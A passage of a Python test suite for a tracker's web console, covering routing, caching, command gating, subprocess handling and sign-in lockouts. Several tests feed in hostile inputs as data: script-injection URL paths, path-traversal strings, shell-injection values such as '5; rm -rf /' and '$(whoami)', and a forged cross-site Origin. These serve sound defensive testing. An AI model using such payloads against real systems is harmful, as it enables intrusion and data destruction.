    status, payload = request(address, f"/api/claims?project={pid}")
    assert status == 200
    assert payload["project"] == pid
    assert isinstance(payload["claims_by_field"], dict)

    assert request(address, "/api/claims?project=999999")[0] == 404
    assert request(address, "/api/claims?project=nope")[0] == 400


def test_one_project_has_its_own_page(server):
    """The project is the thing this database is about, and it had no URL.

    Detail lived in a drawer: React state, no path, so a project could not be
    linked, refreshed or reached with the back button. The same test that pins
    the six views says why that is not good enough — "a page you cannot link to,
    refresh or reach with the back button is a tab".
    """
    address, _ = server
    _status, data = request(address, "/api/dataset")
    pid = data["projects"][0]["id"]

    status, body = request(address, f"/projects/{pid}")
    assert status == 200
    # Both globals, because the front end needs to know which view AND which row.
    assert 'window.DC_VIEW="projects"' in body
    assert f"window.DC_PROJECT={pid}" in body

    # A list view carries no project, and `null` is what JavaScript reads for it.
    assert "window.DC_PROJECT=null" in request(address, "/projects")[1]


def test_a_project_path_that_is_not_an_id_is_a_404(server):
    """Same rule the view paths follow: a typo is visible, not a default page."""
    address, _ = server
    for path in (
        "/projects/abc",
        "/projects/1/x",
        "/projects/-1",
        "/projects/1.0",
        "/projects/2e3",
    ):
        assert request(address, path)[0] == 404, path

    # A trailing slash is the collection, not a malformed member: `route.strip("/")`
    # has folded `/projects/` onto `/projects` since before this route existed.
    assert request(address, "/projects/")[0] == 200


def test_a_project_path_cannot_inject_script_into_the_shell(server):
    """`window.DC_PROJECT` is interpolated into a `<script>` unescaped.

    That is safe only because `_PROJECT_PATH` matches digits and `_route_get`
    parses them to an `int` — so nothing but a number can reach the string. This
    test is here because the comment saying so is not a mechanism, and widening
    that pattern is a script-injection bug rather than a styling choice.

    The property asserted is that the shell is never served for such a path, so
    nothing reaches the interpolation. The 404 body does echo the route it
    refused — but it is `application/json` under `X-Content-Type-Options:
    nosniff`, so a browser cannot be talked into running it as markup.
    """
    address, _ = server
    for attack in (
        '/projects/1"></script><script>alert(1)</script>',
        "/projects/1;alert(1)",
        "/projects/1%22%3E%3Cscript%3E",
        "/projects/<script>",
    ):
        status, body = request(address, attack)
        assert status == 404, attack
        assert "window.DC_PROJECT" not in str(body), attack
        assert "<div id=" not in str(body), attack


def test_one_project_is_fetchable_whole_with_its_claims(server):
    """What the page reads, and the one way it differs from the list payload.

    `claims_by_field` is 48% of the list payload and is left out of it. A page
    whose subject is one project should not be limited by a decision taken to
    keep a 300-row table small, so this route includes it.
    """
    address, _ = server
    _status, data = request(address, "/api/dataset")
    pid = data["projects"][0]["id"]

    status, payload = request(address, f"/api/project?id={pid}")
    assert status == 200
    assert payload["project"]["id"] == pid
    assert isinstance(payload["project"]["claims_by_field"], dict)

    assert request(address, "/api/project?id=999999")[0] == 404
    assert request(address, "/api/project?id=nope")[0] == 400


def test_the_project_page_and_the_table_cannot_disagree(server):
    """A table row is `project_payload` minus a named list, and nothing else.

    Both go through one builder because two would drift, and the page would then
    show a different `filled` count or a different obstacle rationale than the
    row the reader clicked — a contradiction with no visible cause. Since the row
    is now a *subtraction* from the page's payload, that is what this checks, in
    both directions: everything the row has, the page has and agrees about; and
    what the page has and the row does not is exactly the declared list.

    Without this, "built by subtraction" is a comment. With it, a second builder
    cannot be introduced quietly.
    """
    from tracker.webui.dataset import LIST_OMITS, RISK_LIST_FIELDS, STANDING_OMITS

    address, _ = server
    _status, listing = request(address, "/api/projects")
    row = listing["rows"][0]
    _status, payload = request(address, f"/api/project?id={row['id']}")
    page = payload["project"]

    # The row adds exactly one key of its own, and it is a count of what it dropped.
    assert set(row) - set(page) == {"n_sources"}
    assert set(page) - set(row) == set(LIST_OMITS) | {"sources"}

    reduced = {"risks", "standing", "n_sources"}
    for key in (set(page) & set(row)) - reduced:
        assert page[key] == row[key], key

    # The three keys the row carries in reduced form still say the same thing.
    assert row["n_sources"] == len(page["sources"])
    assert [{k: r[k] for k in RISK_LIST_FIELDS} for r in page["risks"]] == row["risks"]
    assert set(page["standing"]) - set(row["standing"]) == set(STANDING_OMITS)
    for key in row["standing"]:
        assert page["standing"][key] == row["standing"][key], key


def test_static_refuses_to_escape_its_root(server):
    address, _ = server
    for attempt in (
        "/static/../../cli.py",
        "/static/..%2f..%2fcli.py",
        "/static/vendor/../../db.py",
    ):
        status, _ = request(address, attempt)
        assert status == 404, f"{attempt} was served"


# --- cache busting -----------------------------------------------------------
#
# Static files were served at bare URLs. The server had no way to tell a browser
# — or a CDN edge in front of a published console — that `app.js` had changed, so
# a restart could leave the operator looking at last week's front end while every
# check on the server side said the new code was being served. It happened, and
# it cost a round trip to work out that nothing was wrong with the code.


def test_the_page_stamps_every_asset_with_its_version(server):
    address, _ = server
    status, body = request(address, "/")
    assert status == 200
    for asset in ("/static/app.js", "/static/app.css", "/static/vendor/react.js"):
        assert f"{asset}?v=" in body, f"{asset} is referenced without a version"
    assert '"/static/app.js"' not in body, "an unstamped reference survived"


def test_editing_a_file_changes_the_url_it_is_served_at(server, tmp_path):
    """The whole point: a changed file cannot be served from anybody's cache."""
    from tracker.webui import assets

    address, _ = server
    target = assets.STATIC_ROOT / "app.css"
    before = assets.version_token(target)
    original = target.read_bytes()
    try:
        target.write_bytes(original + b"\n/* touched */\n")
        assert assets.version_token(target) != before
        _, body = request(address, "/")
        assert f"app.css?v={assets.version_token(target)}" in body
    finally:
        target.write_bytes(original)


def test_a_current_token_is_cacheable_and_anything_else_is_not(server):
    """`immutable` is only safe because the URL changes when the file does.

    Sent for a stale or absent token it would strand a browser on an old bundle,
    which is the failure this whole mechanism exists to prevent.
    """
    from tracker.webui import assets

    address, _ = server
    token = assets.version_token(assets.STATIC_ROOT / "app.js")

    # `private` for the console's own code: an edge cache in front of a published
    # console would otherwise keep app.js and hand it to anybody who asked for it.
    fresh = headers_for(address, f"/static/app.js?v={token}").get("cache-control", "")
    assert fresh.startswith("private") and "immutable" in fresh

    # `public` only for a file every stranger may have anyway.
    site = assets.version_token(assets.PUBLIC_ROOT / "site.css")
    fresh = headers_for(address, f"/static/public/site.css?v={site}").get("cache-control", "")
    assert fresh.startswith("public") and "immutable" in fresh

    for path in ("/static/app.js", "/static/app.js?v=stale-1"):
        assert "immutable" not in headers_for(address, path).get("cache-control", ""), path


def test_the_page_itself_is_never_cached(server):
    """It carries the tokens, so a cached copy would pin every asset with it."""
    address, _ = server
    assert "no-store" in headers_for(address, "/").get("cache-control", "")


def test_stamping_leaves_an_unknown_asset_alone():
    """A reference to a file that is not there must not gain a fake version."""
    from tracker.webui import assets

    html = '<script src="/static/nope.js"></script>'
    assert assets.stamp(html) == html


def test_a_missing_file_still_yields_a_token():
    """Called during a render; raising there would blank the page over nothing."""
    from tracker.webui import assets

    assert assets.version_token(assets.STATIC_ROOT / "not-a-file.js") == "0"


def test_unknown_route_is_a_404_not_a_traceback(server):
    address, _ = server
    status, body = request(address, "/api/nope")
    assert status == 404
    assert "error" in body


# --- the catalog ------------------------------------------------------------


def test_catalog_hides_commands_that_are_not_commands():
    """`_print_standing` was once registered by a stray decorator.

    Anything whose name is not a word is a CLI bug rather than something to
    offer, and the palette must not surface it.
    """
    names = set(catalog.by_name())
    assert not [n for n in names if n.startswith(("_", "-"))]
    assert {"sync", "gaps", "ingest crawl"} <= names


def test_catalog_marks_what_spends_money():
    commands = catalog.by_name()
    assert commands["sync"].cost == "llm"
    assert commands["ingest crawl"].cost == "llm"
    assert commands["gaps"].cost == "free"
    # One LLM call per filing, exactly like an article. It shipped outside
    # LLM_COMMANDS and so ran from the console with no confirmation at all.
    assert commands["ingest edgar"].cost == "llm"


def test_catalog_marks_what_destroys_data():
    """A separate axis from cost, because they are separate losses.

    `merge` spends nothing and is the only command in the console that cannot be
    undone. Reporting that as "spends LLM tokens" would be false, and leaving it
    ungated made a misplaced click delete project rows.
    """
    commands = catalog.by_name()
    merge = commands["merge"]
    assert merge.cost == "free"
    assert merge.destroys and "no undo" in merge.destroys
    assert merge.needs_confirmation
    assert commands["duplicates"].destroys is None  # it only reports
    assert commands["gaps"].needs_confirmation is False


def test_a_destructive_command_needs_its_name_typed_back(seeded_db):
    """The same ritual as an LLM command, for a different reason."""
    runner = Runner(seeded_db)
    with pytest.raises(catalog.InvalidRequest) as exc:
        runner.start("merge", {"--into": 1, "dupe_ids": [2]})
    assert "no undo" in str(exc.value)

    with pytest.raises(catalog.InvalidRequest) as exc:
        runner.start("merge", {"--into": 1, "dupe_ids": [2]}, confirm="yes")
    assert "no undo" in str(exc.value)


def test_the_gate_is_on_the_command_not_its_flags(seeded_db):
    """`--dry-run` must not talk its way past the confirmation.

    A gate that inspects arguments is a gate with a bypass in it: the flag that
    makes the run harmless today is one refactor away from not doing so, and the
    console would have already let the request through.
    """
    runner = Runner(seeded_db)
    with pytest.raises(catalog.InvalidRequest):
        runner.start("merge", {"--into": 1, "dupe_ids": [2], "--dry-run": True})


def test_every_command_the_palette_offers_is_in_a_named_group():
    """`GROUPS` is the one hand-written thing in the catalog, so it falls behind.

    It did: `capex`, `duplicates`, `merge` and `ingest edgar` all arrived and all
    landed in the unnamed "Other" bucket at the bottom of the palette. Only the
    blocked commands belong there — they are listed so their argv can be copied,
    not because anybody groups them.
    """
    grouped = catalog.grouped_json()
    other = [c["cmd"] for g in grouped if g["group"] == "Other" for c in g["items"]]
    assert set(other) <= set(catalog.BLOCKED), f"ungrouped commands: {sorted(other)}"


def test_argv_is_a_list_built_from_the_catalog():
    argv = catalog.build_argv("sync", {"--limit": 5, "--deep": True})
    assert argv[1:] == ["-m", "tracker", "sync", "--limit", "5", "--deep"]


@pytest.mark.parametrize(
    ("cmd", "flags", "expect"),
    [
        ("nope", {}, "unknown command"),
        ("gaps", {"--nope": 1}, "no flag"),
        ("export", {"--out": "/etc/passwd"}, "no flag"),
        ("sync", {"--limit": "5; rm -rf /"}, "must be a number"),
        ("sync", {"--limit": "$(whoami)"}, "must be a number"),
        ("list", {"--phase": "bogus"}, "must be one of"),
        ("serve", {}, "cannot be run from the console"),
    ],
)
def test_catalog_refuses_what_it_does_not_know(cmd, flags, expect):
    with pytest.raises(catalog.InvalidRequest) as exc:
        catalog.build_argv(cmd, flags)
    assert expect in str(exc.value)


def test_a_repeatable_flag_takes_a_list_and_repeats_itself():
    """The Queue's per-article Crawl button needs exactly one URL through.

    `--url` is `list[str]` on the CLI, so click marks it `multiple` and the
    catalog reads that rather than keeping its own list of which flags repeat.
    """
    one = catalog.build_argv("ingest crawl", {"--url": "https://a.example/x"})
    assert one[-2:] == ["--url", "https://a.example/x"]
    many = catalog.build_argv(
        "ingest crawl", {"--url": ["https://a.example/x", "https://b.example/y"]}
    )
    assert many[-4:] == ["--url", "https://a.example/x", "--url", "https://b.example/y"]


def test_a_variadic_positional_takes_a_list_of_ids():
    """The Duplicates card sends a whole group in one request.

    `merge` takes any number of ids as bare arguments, which click models as
    `nargs=-1` rather than as a `multiple` option. Reading only `multiple` refused
    the list and the card could never have folded more than one row.
    """
    argv = catalog.build_argv("merge", {"--into": 3, "dupe_ids": [8, 93, 121]})
    assert argv[1:] == ["-m", "tracker", "merge", "--into", "3", "8", "93", "121"]
    # Options first, positionals last: `merge --into 3 8 93 121` parses, and
    # `merge 8 93 121 --into 3` would swallow the option as an argument.
    assert argv.index("--into") < argv.index("8")


@pytest.mark.parametrize("cmd,flag", [("ingest crawl", "--prompt"), ("sync", "--limit")])
def test_a_list_is_refused_where_the_cli_takes_one_value(cmd, flag):
    """Otherwise it stringifies to "['a', 'b']" and goes through as one argument."""
    with pytest.raises(catalog.InvalidRequest) as exc:
        catalog.build_argv(cmd, {flag: ["a", "b"]})
    assert "single value" in str(exc.value)


def test_crawling_one_url_still_needs_the_confirmation(seeded_db):
    """The button is two-step in the UI; the server rule behind it is unchanged."""
    runner = Runner(seeded_db)
    with pytest.raises(catalog.InvalidRequest) as exc:
        runner.start("ingest crawl", {"--url": "https://a.example/x"})
    assert "spends LLM tokens" in str(exc.value)


def test_a_shell_metacharacter_that_survives_is_still_only_one_argument():
    """Text flags accept anything; it just never becomes shell syntax.

    `--company` is a substring filter, so `;` in it is legitimate input. The
    guarantee is not that the value is sanitised — it is that argv is a list and
    no shell ever sees it.
    """
    argv = catalog.build_argv("list", {"--company": "Micro; rm -rf /"})
    assert argv[-2:] == ["--company", "Micro; rm -rf /"]
    assert not any(part == ";" for part in argv)


# --- the runner -------------------------------------------------------------


def test_an_llm_command_needs_its_name_typed_back(seeded_db):
    runner = Runner(seeded_db)
    with pytest.raises(catalog.InvalidRequest) as exc:
        runner.start("sync", {"--limit": 1})
    assert "spends LLM tokens" in str(exc.value)
    with pytest.raises(catalog.InvalidRequest):
        runner.start("sync", {"--limit": 1}, confirm="yes")


def test_a_second_run_is_refused_rather_than_queued(seeded_db, monkeypatch):
    """SQLite takes one writer; a second run would die partway through."""
    runner = Runner(seeded_db)
    runner._current = type("R", (), {"status": "running", "cmd": "sync"})()
    with pytest.raises(Busy) as exc:
        runner.start("gaps", {})
    assert "still running" in str(exc.value)


def test_writing_a_briefing_costs_money_and_says_so(server):
    """A POST, and gated, because a GET that spends money is a GET a back button
    will make twice."""
    address, _ = server
    status, body = request(address, "/api/overview", "POST", {"project_id": 1})
    assert status == 400
    assert 'confirm="overview"' in body["error"]


@pytest.mark.parametrize(
    ("payload", "status", "expect"),
    [
        ({"project_id": 99999, "confirm": "overview"}, 404, "no project"),
        ({"project_id": "nine"}, 400, "must be an integer"),
        ({}, 400, "must be an integer"),
    ],
)
def test_the_briefing_route_refuses_what_it_cannot_answer(server, payload, status, expect):
    address, _ = server
    got_status, body = request(address, "/api/overview", "POST", payload)
    assert got_status == status
    assert expect in body["error"]


def test_a_briefing_already_written_needs_no_confirmation(server, seeded_db):
    """It has been paid for; making somebody re-confirm to reread it is theatre."""
    from tracker import overview as overview_mod
    from tracker.db import open_db
    from tracker.models import Project

    class _Writer:
        def complete(self, *, system, user, max_tokens=None):
            class R:
                text = "A short briefing about this campus, long enough to be kept."
                model = "test-model"

            return R()

    with session_scope(open_db(seeded_db), commit=False) as session:
        overview_mod.write(session.get(Project, 1), extractor=_Writer())

    address, _ = server
    status, body = request(address, "/api/overview", "POST", {"project_id": 1})
    assert status == 200
    assert body["cached"] is True
    assert "short briefing" in body["text"]


def test_apologising_to_a_dead_socket_does_not_raise_again():
    """`_error` is called from inside `except` blocks, so it must not throw.

    This is the second traceback in the original report. The stream aborted, the
    catch-all handler tried to send a 500, and writing that 500 down the same dead
    socket raised again — this time out of an exception handler, where nothing was
    left to catch it, so it escaped to socketserver.

    Driven directly rather than through a real socket: the behavioural test below
    cannot reliably win the race between a fast command finishing and the client
    disappearing, and a test that only sometimes exercises the bug is not a test.
    """
    import io

    from tracker.webui.server import Handler

    class DeadSocket(io.RawIOBase):
        def write(self, b):
            raise ConnectionAbortedError(10053, "aborted by the host software")

        def writable(self) -> bool:
            return True

    handler = object.__new__(Handler)
    handler.wfile = DeadSocket()
    handler.headers = {}
    handler.command = "GET"
    handler.request_version = "HTTP/1.1"
    handler.requestline = "GET /x HTTP/1.1"
    handler.client_address = ("127.0.0.1", 1)
    handler.server = None

    handler._error(500, "internal error")  # must not raise


def test_a_client_that_hangs_up_between_requests_is_not_a_traceback(seeded_db):
    """The stdlib reads the next request line before any `do_*` method runs.

    So a peer that resets a keep-alive connection between requests — a tab closed,
    a client that closes with part of a response unread — raised out of
    `readline`, past every handler here, and socketserver printed "Exception
    occurred during processing of request" with a traceback for it. Observed in
    this suite as ConnectionAbortedError [WinError 10053], from a test that reads
    a response's headers and closes the socket on its body.
    """
    import socket
    import struct
    from http.server import ThreadingHTTPServer

    class Recording(ThreadingHTTPServer):
        daemon_threads = True

        def __init__(self, *args, **kwargs):
            super().__init__(*args, **kwargs)
            self.errors: list[BaseException | None] = []
            self.finished = threading.Event()

        def handle_error(self, request, client_address):
            self.errors.append(sys.exc_info()[1])

        def process_request_thread(self, request, client_address):
            try:
                super().process_request_thread(request, client_address)
            finally:
                self.finished.set()

    console = Console(seeded_db)
    httpd = Recording(("127.0.0.1", 0), type("Bound", (Handler,), {"console": console}))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        sock = socket.create_connection(httpd.server_address, timeout=10)
        sock.sendall(b"GET /api/health HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")
        assert sock.recv(64).startswith(b"HTTP/1.1 200")
        # Linger zero: close with a reset rather than a FIN, which is what an
        # abandoned keep-alive socket turns into.
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
        sock.close()
        assert httpd.finished.wait(10), "the connection's thread never ended"
        assert httpd.errors == [], f"socketserver was handed {httpd.errors}"
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def test_every_connection_failure_windows_can_raise_is_caught():
    """`ConnectionError` covers all of them; the old tuple covered two of four.

    Guards the fix by construction rather than by hoping a test happens to
    provoke the right errno on the right platform.
    """
    for kind in (
        BrokenPipeError,
        ConnectionResetError,
        ConnectionAbortedError,
        ConnectionRefusedError,
    ):
        assert issubclass(kind, ConnectionError)

    source = (assets.STATIC_ROOT.parent / "server.py").read_text(encoding="utf-8")
    assert "except (BrokenPipeError, ConnectionResetError)" not in source
    # A client that stopped reading is the same case as one that left, now that
    # the socket has a timeout, so the clause names both.
    caught = source.count("except (ConnectionError, TimeoutError)")
    assert caught >= 3, "_error, do_GET and do_POST"


def test_a_run_targets_the_database_the_console_is_serving(seeded_db, tmp_path):
    """The child must be told which database, not left to resolve a default.

    `--db` is blocked as a request flag so a caller cannot redirect a run; the
    runner therefore has to inject it. Without this a run started from a console
    opened on one database silently operated on whichever one its working
    directory implied.
    """
    argv = catalog.build_argv("gaps", {}, db_path=seeded_db)
    assert argv[1:4] == ["-m", "tracker", "--db"]
    assert argv[4] == str(seeded_db)
    assert argv[5] == "gaps"


# --- colour -----------------------------------------------------------------


@pytest.fixture(scope="module")
def colour_db(tmp_path_factory) -> str:
    """A database at this checkout's own schema version, for the colour probes.

    They are the only tests here that shell out to the real CLI, and without a
    database of their own they read the developer's `data/tracker.db`. That one
    goes stale the moment a migration lands: `gaps` then refuses to run, prints
    the refusal to *stderr*, and leaves stdout empty.

    Which breaks these three asymmetrically, and that is the part worth guarding
    against. Empty output has no escape sequences in it, so the probe asserting
    colour is present fails loudly — while the two asserting colour is *absent*
    keep passing, having checked nothing at all. Landing migrations 0011-0013 did
    exactly this, and only one of the three said so.

    Empty is enough; `gaps` prints a coloured "database is empty" line, so there
    is nothing to seed.
    """
    from tracker.db import init_db

    path = tmp_path_factory.mktemp("colour") / "tracker.db"
    init_db(path)
    return str(path)


def _run_gaps(db: str, extra_env: dict[str, str], drop: tuple[str, ...] = ()) -> str:
    import subprocess

    env = {
        **os.environ,
        "COLUMNS": "160",
        "PYTHONIOENCODING": "utf-8",
        "TRACKER_DB": db,
        **extra_env,
    }
    for key in drop:
        env.pop(key, None)
    result = subprocess.run(
        [sys.executable, "-m", "tracker", "gaps"],
        capture_output=True,
        text=True,
        encoding="utf-8",
        env=env,
        timeout=120,
    )
    # A command that refused to run says so on stderr and prints nothing here,
    # which would satisfy both "is not coloured" assertions below for entirely
    # the wrong reason.
    assert result.stdout.strip(), f"`tracker gaps` printed nothing; stderr: {result.stderr!r}"
    return result.stdout


SGR = re.compile(r"\x1b\[[0-9;]*m")


def test_forcing_colour_actually_produces_escapes(colour_db):
    """`FORCE_COLOR` alone is not enough on Windows, and it fails silently.

    Rich honours it — `is_terminal` goes True — and then picks
    `ColorSystem.WINDOWS`, which paints via the console API rather than writing
    escapes. Down a pipe that API does nothing, so the markup is stripped and
    nothing replaces it. `cli._forced_colour` names an ANSI dialect to fix it;
    this asserts the fix rather than the flag.
    """
    out = _run_gaps(colour_db, {"FORCE_COLOR": "1", "COLORTERM": "truecolor"}, drop=("NO_COLOR",))
    assert SGR.search(out), "colour was forced and no escape sequences came out"


def test_piping_without_asking_stays_plain(colour_db):
    """The default has not changed: `tracker gaps > file` is still plain text."""
    out = _run_gaps(colour_db, {}, drop=("FORCE_COLOR", "NO_COLOR"))
    assert not SGR.search(out)


def test_no_color_beats_force_color(colour_db):
    """https://no-color.org — set means no colour, whatever else was asked for."""
    out = _run_gaps(colour_db, {"FORCE_COLOR": "1", "NO_COLOR": "1"})
    assert not SGR.search(out)


def test_the_runner_asks_for_colour_and_removes_what_would_suppress_it(monkeypatch):
    """The env the runner builds, read as a value rather than as its own source."""
    from tracker.webui import runner as runner_mod

    # Both of these suppress colour even when it has been forced, so inheriting
    # one from the operator's shell would silently undo the whole mechanism.
    monkeypatch.setenv("NO_COLOR", "1")
    monkeypatch.setenv("TTY_COMPATIBLE", "0")

    # Inherited, never rewritten. An earlier version set TERM=dumb, which makes
    # Rich a dumb terminal and kills the colour whatever else has been forced.
    monkeypatch.setenv("TERM", "xterm-256color")

    env = runner_mod._child_env()
    assert env["FORCE_COLOR"] == "1"
    assert env["COLORTERM"] == "truecolor"
    assert "NO_COLOR" not in env
    assert "TTY_COMPATIBLE" not in env
    assert env["TERM"] == "xterm-256color"


def test_the_child_is_told_how_wide_its_reader_is():
    """Rich wraps to COLUMNS, so the caller has to pass the truth.

    The TUI's log is whatever the window is; the console's wraps in CSS and keeps
    the default. Getting this wrong breaks every long line twice — once at the
    width the child was told and again at the width it is displayed in, with the
    second break landing mid-sentence.
    """
    from tracker.webui import runner as runner_mod

    assert runner_mod._child_env()["COLUMNS"] == str(runner_mod.DEFAULT_COLUMNS)
    assert runner_mod._child_env(96)["COLUMNS"] == "96"


# --- the gate ---------------------------------------------------------------

PASSWORD = "correct horse battery"
EMAIL = "reader@example.com"


def _account(db_path, email=EMAIL, password=PASSWORD):
    """One account in `db_path`, created the way the CLI creates one."""
    from tracker import accounts
    from tracker.db import open_db, session_scope

    with session_scope(open_db(db_path, readonly=False)) as session:
        return accounts.create(session, email, password).id


@pytest.fixture
def gated(seeded_db):
    """A console with one account on it, on an ephemeral loopback port.

    **An account is what closes the gate**, where a password used to be. There is
    no flag for it: the server counts rows, so a test that wants an open console
    simply does not make one — see `test_no_accounts_means_no_gate`.
    """
    from http.server import ThreadingHTTPServer

    _account(seeded_db)
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True).start()
    try:
        yield httpd.server_address, console
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def raw(address, path, method="GET", body=None, cookie=None, headers=None):
    """A request that keeps the response headers, for cookie assertions."""
    conn = HTTPConnection(*address, timeout=30)
    head = {"Content-Type": "application/json", **(headers or {})}
    if cookie:
        head["Cookie"] = cookie
    conn.request(method, path, body=json.dumps(body) if body is not None else None, headers=head)
    response = conn.getresponse()
    payload = response.read().decode("utf-8")
    result = (response.status, dict(response.getheaders()), payload)
    conn.close()
    return result


def sign_in(address, password=PASSWORD, email=EMAIL):
    status, headers, _ = raw(address, "/api/login", "POST", {"email": email, "password": password})
    cookie = headers.get("Set-Cookie", "").split(";")[0]
    return status, cookie


@pytest.mark.parametrize(
    "path",
    [
        "/api/dataset",
        "/api/map",
        "/api/updates",
        "/api/claims",
        "/api/health",
        "/static/app.js",
        "/static/views-map.js",
        "/static/app.css",
        "/api",
        "/api/admin/users",
        "/static/vendor/meridian/styles.css",
        # The pages live beside the public files, and are never served from there.
        "/static/public/signin.html",
        "/static/public/home.html",
        # Every spelling that could reach past the allowlist: traversal, encoded
        # traversal, a case the filesystem folds, and a trailing slash.
        "/static/public/../app.js",
        "/static/public/%2e%2e/app.js",
        "/static/PUBLIC/site.css",
        "/static/public/site.css/",
        # The latin-ext subset of a public face: only the Latin files are public.
        "/static/vendor/fonts/jizBRFtNs2ka5fXjeivQ4LroWlx-6zsTjmbI.woff2",
    ],
)
def test_nothing_is_served_before_signing_in(gated, path):
    """Blanket, not just the page: an anonymous request reaches the public pages and
    `assets.PUBLIC_STATIC` and nothing else.

    Serving the app bundle or a health check to the open internet would leak the
    shape of what is behind the gate for no benefit.
    """
    address, _ = gated
    status, _, body = raw(address, path)
    assert status == 401, f"{path} was served to an anonymous request"
    assert "sign in" in body
    # And specifically not the asset itself.
    assert "React" not in body and "dc-tracker console" not in body


def test_a_stranger_gets_the_front_page_and_a_401_for_assets(gated):
    """Both withhold the console; only one of them is usable.

    Answering a request for `app.js` with a page and a 200 hands a browser HTML
    where it asked for a script, so an expired session surfaces as a parse error
    rather than as "you are signed out".
    """
    address, _ = gated
    status, _, body = raw(address, "/")
    assert status == 200
    assert 'href="/signin"' in body and 'href="/register"' in body
    assert "window.DC_VIEW" not in body and "/static/app.js" not in body, "the console shell"
    status, _, body = raw(address, "/signin")
    assert status == 200 and 'data-page="signin"' in body
    assert raw(address, "/static/app.js")[0] == 401


#: Every public page at a URL that serves it to a stranger, by `PUBLIC_PAGES` key.
#: The two token pages need a token, or they redirect to the page that mails one.
PUBLIC_URLS = {
    "": "/",
    "index.html": "/index.html",
    "signin": "/signin",
    "register": "/register",
    "forgot": "/forgot",
    "reset": "/reset?t=x",
    "confirm": "/confirm?t=x",
}

#: The public pages above plus the 404 page, which a stranger reads just as often,
#: and the documentation's page shell (`webui/docsite.py`), which anybody may read.
PUBLIC_DOCUMENTS = [*PUBLIC_URLS.values(), "/nonsense", "/docs/", "/status/"]


def test_every_public_page_has_a_url_here():
    """So a page added to `PUBLIC_PAGES` cannot be missed by the tests below."""
    assert set(PUBLIC_URLS) == set(assets.PUBLIC_PAGES)


@pytest.mark.parametrize(
    "path", [*PUBLIC_DOCUMENTS, "/static/public/site.css", "/static/public/site.js"]
)
def test_no_public_file_leaks_anything(gated, path):
    """Nothing a stranger can fetch names the data, the console's code or how to run it.

    `vendor/` is not on the list: `site.css` names `vendor/fonts` legitimately, and
    `test_everything_a_public_page_asks_for_is_public` is what says which of those
    files a stranger may have.
    """
    address, _ = gated
    status, _, body = raw(address, path)
    assert status == (404 if path == "/nonsense" else 200), path
    for leak in (
        "Fairwater",
        "Microsoft",
        "/api/dataset",
        "tracker serve",
        "_ds_bundle",
        "app.js",
        "DC_VIEW",
        "React",
    ):
        assert leak not in body, f"{path} mentions {leak}"


def test_the_map_figures_are_the_capex_pages(gated):
    """The Map view's totals, stages and states, behind the sign-in like the rest."""
    address, _console = gated
    _, cookie = sign_in(address)
    status, _, body = raw(address, "/api/map", cookie=cookie)
    data = json.loads(body)
    assert status == 200
    assert set(data) == {"updated_at", "totals", "stages", "states", "skipped"}
    assert data["totals"]["campuses"] == 1 and data["totals"]["planned_mw"] == 900.0
    assert data["states"] == {"WI": {"campuses": 1, "planned_mw": 900.0}}
    assert sum(data["stages"].values()) == 1 and data["skipped"] == []


def test_signing_in_sets_an_httponly_lax_session_cookie(gated):
    address, _ = gated
    status, headers, _ = raw(address, "/api/login", "POST", {"email": EMAIL, "password": PASSWORD})
    assert status == 200
    cookie = headers["Set-Cookie"]
    assert "HttpOnly" in cookie, "a script must not be able to read the session"
    assert "SameSite=Lax" in cookie, "this is what blocks a cross-site POST to /api/watch"
    assert "Path=/" in cookie
    # Not marked Secure here: the test connection is plain http, and marking it
    # Secure would mean the browser never sent it back.
    assert "Secure" not in cookie


def test_a_session_opens_every_route(gated):
    address, _ = gated
    _, cookie = sign_in(address)
    for path in ("/api/dataset", "/api/updates", "/api/health", "/static/app.js"):
        status, _, _ = raw(address, path, cookie=cookie)
        assert status == 200, path
    status, _, body = raw(address, "/", cookie=cookie)
    assert status == 200 and 'window.DC_VIEW=""' in body, "still on the front page"


def test_a_wrong_password_is_401_and_grants_nothing(gated):
    address, _ = gated
    status, cookie = sign_in(address, "wrong")
    assert status == 401
    assert not cookie
    assert raw(address, "/api/dataset")[0] == 401


def test_a_forged_cookie_is_not_a_session(gated):
    address, _ = gated
    from tracker.webui.auth import COOKIE

    for forged in (f"{COOKIE}=x", f"{COOKIE}=", f"{COOKIE}=" + "a" * 43, "other=1"):
        assert raw(address, "/api/dataset", cookie=forged)[0] == 401


def test_signing_out_revokes_the_session(gated):
    address, _ = gated
    _, cookie = sign_in(address)
    assert raw(address, "/api/dataset", cookie=cookie)[0] == 200
    assert raw(address, "/api/logout", "POST", {}, cookie=cookie)[0] == 200
    assert raw(address, "/api/dataset", cookie=cookie)[0] == 401


def test_a_cross_site_post_is_refused(gated):
    """Second lock. SameSite=Lax is the first, but it lives in the browser."""
    address, _ = gated
    _, cookie = sign_in(address)
    status, _, body = raw(
        address,
        "/api/watch",
        "POST",
        {"action": "add", "entry": "xAI"},
        cookie=cookie,
        headers={"Origin": "https://evil.example"},
    )
    assert status == 403
    assert "cross-site" in body


def test_repeated_failures_lock_the_gate(gated):
    """A published URL means an unattended login form.

    A short password is only safe if guessing is slow. Eight tries then fifteen
    minutes makes even a small keyspace unreachable, and the lockout says so
    rather than repeating "wrong password" at someone who mistyped.
    """
    address, console = gated
    for _ in range(console.gate.max_failures):
        assert sign_in(address, "wrong")[0] == 401
    status, _, body = raw(address, "/api/login", "POST", {"email": EMAIL, "password": "wrong"})
    assert status == 429
    assert "Locked" in body
    # And the lockout holds even for the right password, or it is not a lockout.
    assert raw(address, "/api/login", "POST", {"email": EMAIL, "password": PASSWORD})[0] == 429


def test_the_gate_closes_globally_not_just_per_client(gated):
    """Per-client lockout alone is the wrong shape against a published URL.

    The counter keys on `CF-Connecting-IP`, so an attacker with a thousand
    addresses would get a thousand budgets. The global counter is what makes the
    guess rate a property of the gate rather than of the address pool — and it is
    what lets a short password be safe.
    """
    address, console = gated
    limit = console.gate.global_max_failures
    for i in range(limit):
        # A different client every time: the per-client limit is never reached.
        raw(
            address,
            "/api/login",
            "POST",
            {"email": EMAIL, "password": "wrong"},
